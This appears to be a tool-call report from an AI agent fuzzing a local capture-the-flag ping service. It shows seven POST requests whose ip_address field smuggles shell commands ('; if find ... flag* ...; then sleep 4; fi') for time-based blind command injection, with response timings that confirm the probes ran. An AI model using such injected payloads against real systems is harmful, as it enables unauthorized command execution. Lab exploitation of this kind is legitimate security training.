# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MqBAHi1dp2mNxjt7Z2fsNrNIWA
- **Identifier**: narrow_flag_dir

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form:
    ip_address: '{{params(payload)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 7
method: POST
query: {}
redirect-times: 3
runtime_id: b57dc3d1-f0dd-43a4-8b39-0ac8afe184bc
timeout: 20
url: http://127.0.0.1:32835/ping
variables:
    payload:
        - 127.0.0.1
        - 127.0.0.1; if find / -maxdepth 1 -name 'flag*' >/dev/null 2>&1; then sleep 4; fi
        - 127.0.0.1; if find /app -maxdepth 2 -name 'flag*' >/dev/null 2>&1; then sleep 4; fi
        - 127.0.0.1; if find /home -maxdepth 3 -name 'flag*' >/dev/null 2>&1; then sleep 4; fi
        - 127.0.0.1; if find /srv /opt /var/www /tmp -maxdepth 3 -name 'flag*' >/dev/null 2>&1; then sleep 4; fi
        - 127.0.0.1; if find /usr /etc -maxdepth 2 -name 'flag*' >/dev/null 2>&1; then sleep 4; fi
        - 127.0.0.1; if find / -maxdepth 2 -name 'flag*' -perm -004 >/dev/null 2>&1; then sleep 4; fi
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 281,
      "duration_ms": 1043,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 20\r\n\r\nip_address=127.0.0.1",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 264,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:56 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 281\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2022298478.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:56 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 281\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 455,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 370,
      "duration_ms": 5055,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 115\r\n\r\nip_address=127.0.0.1%3B+if+find+%2F+-maxdepth+1+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 360,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:01 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 370\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find / -maxdepth 1 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1725090990.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:01 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 370\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find / -maxdepth 1 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 544,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 373,
      "duration_ms": 5055,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 118\r\n\r\nip_address=127.0.0.1%3B+if+find+%2Fapp+-maxdepth+2+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 363,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:06 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 373\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find /app -maxdepth 2 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4070262314.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:06 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 373\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find /app -maxdepth 2 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 547,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 374,
      "duration_ms": 5045,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 119\r\n\r\nip_address=127.0.0.1%3B+if+find+%2Fhome+-maxdepth+3+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 364,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:11 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 374\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find /home -maxdepth 3 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2032623284.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:11 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 374\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find /home -maxdepth 3 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 548,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 392,
      "duration_ms": 1052,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 145\r\n\r\nip_address=127.0.0.1%3B+if+find+%2Fsrv+%2Fopt+%2Fvar%2Fwww+%2Ftmp+-maxdepth+3+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 390,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:12 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 392\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find /srv /opt /var/www /tmp -maxdepth 3 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2538885117.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:12 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 392\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find /srv /opt /var/www /tmp -maxdepth 3 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 566,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 378,
      "duration_ms": 5059,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 125\r\n\r\nip_address=127.0.0.1%3B+if+find+%2Fusr+%2Fetc+-maxdepth+2+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 370,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:17 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 378\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find /usr /etc -maxdepth 2 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-107767727.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:17 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 378\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find /usr /etc -maxdepth 2 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 552,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 381,
      "duration_ms": 5077,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 126\r\n\r\nip_address=127.0.0.1%3B+if+find+%2F+-maxdepth+2+-name+%27flag%2A%27+-perm+-004+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 371,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:22 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 381\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find / -maxdepth 2 -name \u0026#39;flag*\u0026#39; -perm -004 \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1579428754.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:48:22 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 381\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find / -maxdepth 2 -name \u0026#39;flag*\u0026#39; -perm -004 \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 555,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1075103166.txt",
  "request_completed_count": 7,
  "request_count": 7,
  "request_sent_count": 7,
  "response_received_count": 7,
  "status_code_distribution": {
    "200": 7
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 7 requests, concurrent=1 ===
[info] [1/7] http://127.0.0.1:32835/ping -> status=200, body=281 bytes, duration=1043ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/7] http://127.0.0.1:32835/ping -> status=200, body=370 bytes, duration=5055ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/7] http://127.0.0.1:32835/ping -> status=200, body=373 bytes, duration=5055ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/7] http://127.0.0.1:32835/ping -> status=200, body=374 bytes, duration=5045ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/7] http://127.0.0.1:32835/ping -> status=200, body=392 bytes, duration=1052ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/7] http://127.0.0.1:32835/ping -> status=200, body=378 bytes, duration=5059ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/7] http://127.0.0.1:32835/ping -> status=200, body=381 bytes, duration=5077ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1075103166.txt
[info] === Batch Request Summary ===
Total: 7, Sent: 7, Responses: 7, Filtered: 0, Transport errors: 0
Status distribution: map[200:7]

--- Request #1 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 281 bytes
Duration: 1043ms
request #1 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

ip_address=127.0.0.1
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2022298478.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:47:56 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 281

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #2 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 370 bytes
Duration: 5055ms
request #2 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 115

ip_address=127.0.0.1%3B+if+find+%2F+-maxdepth+1+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1725090990.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:48:01 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 370

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; if find / -maxdepth 1 -name &#39;flag*&#39; &gt;/dev/null 2&gt;&amp;1; then sleep 4; fi</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #3 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 373 bytes
Duration: 5055ms
request #3 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

ip_address=127.0.0.1%3B+if+find+%2Fapp+-maxdepth+2+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4070262314.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:48:06 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 373

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; if find /app -maxdepth 2 -name &#39;flag*&#39; &gt;/dev/null 2&gt;&amp;1; then sleep 4; fi</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #4 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 374 bytes
Duration: 5045ms
request #4 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 119

ip_address=127.0.0.1%3B+if+find+%2Fhome+-maxdepth+3+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2032623284.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:48:11 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 374

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; if find /home -maxdepth 3 -name &#39;flag*&#39; &gt;/dev/null 2&gt;&amp;1; then sleep 4; fi</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #5 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 392 bytes
Duration: 1052ms
request #5 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 145

ip_address=127.0.0.1%3B+if+find+%2Fsrv+%2Fopt+%2Fvar%2Fwww+%2Ftmp+-maxdepth+3+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2538885117.txt
Response:
